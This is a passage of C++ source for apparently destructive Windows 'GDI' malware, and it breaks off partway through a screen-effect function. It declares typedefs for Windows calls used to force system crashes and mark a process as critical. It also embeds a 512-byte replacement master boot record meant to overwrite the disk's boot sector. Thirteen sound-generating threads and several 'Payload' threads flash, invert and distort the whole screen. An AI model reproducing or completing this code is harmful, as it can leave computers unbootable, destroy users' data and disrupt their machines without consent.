#define _UNICODE
#include <windows.h>
#include <mmsystem.h>
#include <mmsystem.h>
#include <stdio.h>
#include <string.h>
#include <wchar.h>
#include <tchar.h>
#include <ctime>
#include <iostream>
#include <windowsx.h>
#include <math.h>
#include <time.h>
#include <wchar.h>
#include <string.h>
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdi32.lib")

typedef LONG NTSTATUS;
#define NTAPI __stdcall
typedef LONG (NTAPI *NRHEdef)(LONG, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
typedef LONG (NTAPI *RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *RSPICdef)(BOOLEAN, PBOOLEAN, BOOLEAN);

DWORD g_XorShiftState = 0x12345678;
volatile BOOL g_stopSound = FALSE;
volatile BOOL g_stopFx = FALSE;

typedef DWORD (WINAPI* Proc_t)(LPVOID);

DWORD WINAPI SafeFx(LPVOID p) {
    Proc_t f = (Proc_t)p;
    while (!g_stopFx) {
        if (f) f(NULL);
        Sleep(5);
    }
    return 0;
}

static void StopSound(HANDLE h) {
    g_stopSound = TRUE;
    if (h) WaitForSingleObject(h, 1500);
    g_stopSound = FALSE;
    if (h) CloseHandle(h);
}

static void StopFx(HANDLE* arr, int n) {
    g_stopFx = TRUE;
    for (int i = 0; i < n; ++i) {
        if (arr[i]) {
            if (WaitForSingleObject(arr[i], 6000) == WAIT_TIMEOUT) TerminateThread(arr[i], 0);
            CloseHandle(arr[i]);
            arr[i] = NULL;
        }
    }
    Sleep(50);
    Sleep(50); g_stopFx = FALSE;
}
unsigned char MasterBootRecord[512] = {
	0xB8, 0xC0, 0x07, 0x8E, 0xD8, 0xBE, 0x59, 0x00, 0xE8, 0x08, 0x00, 0xE8,
	0x3A, 0x00, 0xE8, 0x2E, 0x00, 0xEB, 0xF5, 0x50, 0x1E, 0x53, 0xB4, 0x00,
	0xB0, 0x13, 0xCD, 0x10, 0xB8, 0x00, 0xA0, 0x8E, 0xD8, 0xB0, 0x00, 0xBB,
	0x00, 0x00, 0x3E, 0x88, 0x07, 0xFE, 0xC0, 0x43, 0x81, 0xFB, 0xFF, 0xF9,
	0x75, 0xF4, 0xE8, 0x0A, 0x00, 0xB4, 0x00, 0xB0, 0x03, 0xCD, 0x10, 0x5B,
	0x1F, 0x58, 0xC3, 0x50, 0xB4, 0x00, 0xB0, 0x00, 0xCD, 0x16, 0x58, 0xC3,
	0x50, 0x56, 0xB4, 0x0E, 0xFC, 0xAC, 0x3C, 0x00, 0x74, 0x04, 0xCD, 0x10,
	0xEB, 0xF7, 0x5E, 0x58, 0xC3, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA
};
DWORD WINAPI Sound1(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 11025 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { DWORD mod = t & (t >> 3); buffer[t] = (char)(mod != 0 ? (t >> (t % mod)) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound2(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 11025 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)((t >> (64 & 31)) & t); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound3(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 22050, 22050, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 22050 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { DWORD mod = t % 257; buffer[t] = (char)(mod != 0 ? ((t % 255) % mod) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound4(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)(t != 0 ? ((((t % 255) * (t % 257)) % t) >> 1) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound5(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 44100, 44100, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 44100 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)(t != 0 ? ((((t % 255) * (t % 257)) % t) >> 1) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound6(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { DWORD st = t * 64; buffer[t] = (char)(st != 0 ? ((((st % 255) * (st % 257)) % st) >> 1) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound7(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { DWORD mod = t % 257; buffer[t] = (char)(mod != 0 ? (((t % 255) % mod) * t) : 0); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound8(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    DWORD localSeed = (DWORD)GetTickCount() ^ 0x8888;
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { localSeed = localSeed * 1103515245 + 12345; double r = (double)((localSeed >> 16) & 0x7FFF) / 32767.0; buffer[t] = (char)(t * r); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound9(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)(((t >> 6) ^ (t & (t >> 9)) ^ (t >> 12)) | (((t >> 6) | (t << 1)) + ((t >> 5) | (t << 3) | (t >> 3)) | (t >> 2) | (t << 1))); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound10(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)(((3 * ((t >> 1) + 20) * t) >> ((14 * t) & 31)) >> 18); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound11(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { DWORD inner = ((t + ((t >> 15) | 1) * (t - 1280)) ^ t) >> 10; buffer[t] = (char)(t * (t ^ inner)); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound12(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 48000 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)((t | 333) * (t >> 6)); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}
DWORD WINAPI Sound13(LPVOID lpParam) {
    HWAVEOUT hWaveOut = 0;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 44100, 44100, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) return 0;
    const int bufferSize = 44100 * 30;
    char* buffer = new char[bufferSize];
    for (DWORD t = 0; t < (DWORD)bufferSize; ++t) { buffer[t] = (char)((t & (t >> 12)) | (t * (t & (t >> 12)))); }
    WAVEHDR header = { buffer, (DWORD)bufferSize, 0, 0, 0, 0, 0, 0 };
    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
    while ((header.dwFlags & WHDR_DONE) == 0 && !g_stopSound) Sleep(10);
    waveOutReset(hWaveOut);
    waveOutReset(hWaveOut);
 waveOutReset(hWaveOut); waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR)); waveOutClose(hWaveOut);
    delete[] buffer; return 0;
}

DWORD WINAPI Payload1(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    DWORD rops[3] = { 0x999999, SRCAND, SRCCOPY }; double phase = 0.0; int step = 0;
    HDC hdcScreen = GetDC(NULL); if (!hdcScreen) return 1;
    HDC hdcMem = CreateCompatibleDC(hdcScreen); HBITMAP hbm = CreateCompatibleBitmap(hdcScreen, w, h);
    ReleaseDC(NULL, hdcScreen);
    if (!hdcMem || !hbm) { if (hbm) DeleteObject(hbm); if (hdcMem) DeleteDC(hdcMem); return 1; }
    SelectObject(hdcMem, hbm);
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(25); continue; }
        BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        DWORD rop = rops[step % 3];
        for (int x = 0; x < w; x += 2) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; int dy = (int)(sin(phase + x * 0.03) * 14.0); BitBlt(hdc, x, dy, 2, h, hdcMem, x, 0, rop); }
        ReleaseDC(NULL, hdc); phase += 0.18; step++; Sleep(25);
    } return 0;
}
DWORD WINAPI Payload2(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x2222);
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(10); continue; }
        HPEN hPen = CreatePen(PS_SOLID, (rand() % 18) + 4, RGB(rand() % 256, rand() % 256, rand() % 256));
        if (hPen) { HGDIOBJ oldPen = SelectObject(hdc, hPen); POINT pts[4]; for (int i = 0; i < 4; ++i) { pts[i].x = rand() % (w + 200) - 100; pts[i].y = rand() % (h + 200) - 100; } PolyBezier(hdc, pts, 4); SelectObject(hdc, oldPen); DeleteObject(hPen); }
        ReleaseDC(NULL, hdc); Sleep(10);
    } return 0;
}
DWORD WINAPI Invert(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x9999);
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(25); continue; }
        int cx = rand() % w; int cy = rand() % h; int maxHalf = (rand() % 220) + 40; int step = (rand() % 14) + 6;
        HBRUSH hBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        if (hBrush) { HGDIOBJ oldBrush = SelectObject(hdc, hBrush); for (int r = 10; r <= maxHalf; r += step) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; PatBlt(hdc, cx - r, cy - r, r * 2, r * 2, 0x999999); Sleep(12); } SelectObject(hdc, oldBrush); DeleteObject(hBrush); }
        ReleaseDC(NULL, hdc); Sleep(25);
    } return 0;
}
DWORD WINAPI Payload3(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x3333);
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(15); continue; }
        int hy = rand() % h; int hh = (rand() % 90) + 15; int hw = (rand() % (w / 2)) + 150; int hx = rand() % (w - hw > 0 ? w - hw : 1);
        PatBlt(hdc, hx, hy, hw, hh, PATINVERT);
        int vx = rand() % w; int vw = (rand() % 90) + 15; int vh = (rand() % (h / 2)) + 150; int vy = rand() % (h - vh > 0 ? h - vh : 1);
        PatBlt(hdc, vx, vy, vw, vh, PATINVERT);
        ReleaseDC(NULL, hdc); Sleep(15);
    } return 0;
}
DWORD WINAPI Sines(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x4411); double phase = 0.0;
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(15); continue; }
        LOGBRUSH lb = { BS_SOLID, RGB(rand() % 256, rand() % 256, rand() % 256), 0 };
        HPEN hPen = ExtCreatePen(PS_GEOMETRIC | PS_SOLID | PS_ENDCAP_ROUND | PS_JOIN_ROUND, (rand() % 14) + 4, &lb, 0, NULL);
        if (hPen) { HGDIOBJ oldPen = SelectObject(hdc, hPen); POINT bez[4]; for (int i = 0; i < 4; ++i) { bez[i].x = rand() % (w + 150) - 75; bez[i].y = rand() % (h + 150) - 75; } PolyBezier(hdc, bez, 4); POINT wave[32]; int baseY = rand() % h; double amp = (double)((rand() % 90) + 20); double freq = 0.02 + (double)(rand() % 50) * 0.002; for (int i = 0; i < 32; ++i) { wave[i].x = (w * i) / 31; wave[i].y = baseY + (int)(sin(phase + wave[i].x * freq) * amp); } Polyline(hdc, wave, 32); SelectObject(hdc, oldPen); DeleteObject(hPen); }
        ReleaseDC(NULL, hdc); phase += 0.25; Sleep(15);
    } return 0;
}
DWORD WINAPI Colors(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN); double t = 0.0;
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(30); continue; }
        PatBlt(hdc, 0, 0, w, h, PATINVERT); ReleaseDC(NULL, hdc); t += 0.12; Sleep(30);
    } return 0;
}
DWORD WINAPI Random(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    srand((unsigned int)GetTickCount() ^ 0x4433);
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(15); continue; }
        int hy = rand() % h; int hh = (rand() % 85) + 12; int hw = (rand() % (w / 2)) + 120; int hx = rand() % (w - hw > 0 ? w - hw : 1); PatBlt(hdc, hx, hy, hw, hh, PATINVERT);
        int vx = rand() % w; int vw = (rand() % 85) + 12; int vh = (rand() % (h / 2)) + 120; int vy = rand() % (h - vh > 0 ? h - vh : 1); PatBlt(hdc, vx, vy, vw, vh, PATINVERT);
        ReleaseDC(NULL, hdc); Sleep(15);
    } return 0;
}
DWORD WINAPI Payload5(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    DWORD rops[4] = { PATINVERT, DSTINVERT, 0x999999, PATPAINT };
    srand((unsigned int)GetTickCount() ^ 0x5555);
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(60); continue; } PatBlt(hdc, 0, 0, w, h, rops[rand() % 4]); ReleaseDC(NULL, hdc); Sleep(60); } return 0;
}
DWORD WINAPI figure(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN);
    DWORD rops[6] = { PATINVERT, DSTINVERT, 0x999999, PATCOPY, PATPAINT, 0x5A0049 };
    srand((unsigned int)GetTickCount() ^ 0x5566);
    while (!g_stopFx) { HDC hdc = GetDC(NULL); if (!hdc) { Sleep(8); continue; } int size = (rand() % 240) + 20; int x = rand() % (w - size > 0 ? w - size : 1); int y = rand() % (h - size > 0 ? h - size : 1); PatBlt(hdc, x, y, size, size, rops[rand() % 6]); ReleaseDC(NULL, hdc); Sleep(8); } return 0;
}
DWORD WINAPI Payload6(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN); int h = GetSystemMetrics(SM_CYSCREEN); double phase = 0.0; int gridStep = 40;
    while (!g_stopFx) {
        HDC hdc = GetDC(NULL); if (!hdc) { Sleep(20); continue; }
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        for (int x = 0; x < w; x += gridStep) { if (g_stopFx) break; if (g_stopFx) break; if (g_stopFx) break; double p = phase + x * 0.015; BYTE r = (BYTE)(sin(p) * 127.0 + 128.0); BYTE g = (BYTE)(sin(p + 2.094) * 127.0 + 128.0); BYTE b = (BYTE)(sin(p + 4.188) * 127.0 + 128.0); HPEN hPen = CreatePen(PS_SOLID, 2, RGB(r, g, b)); if (hPen) { HGDIOBJ oldPen = SelectObject(hdc, hPen); MoveToEx(hdc, x, 0, NULL); LineTo(hdc, x, h); SelectObject(hdc, oldPen); DeleteObject(hPen); } }
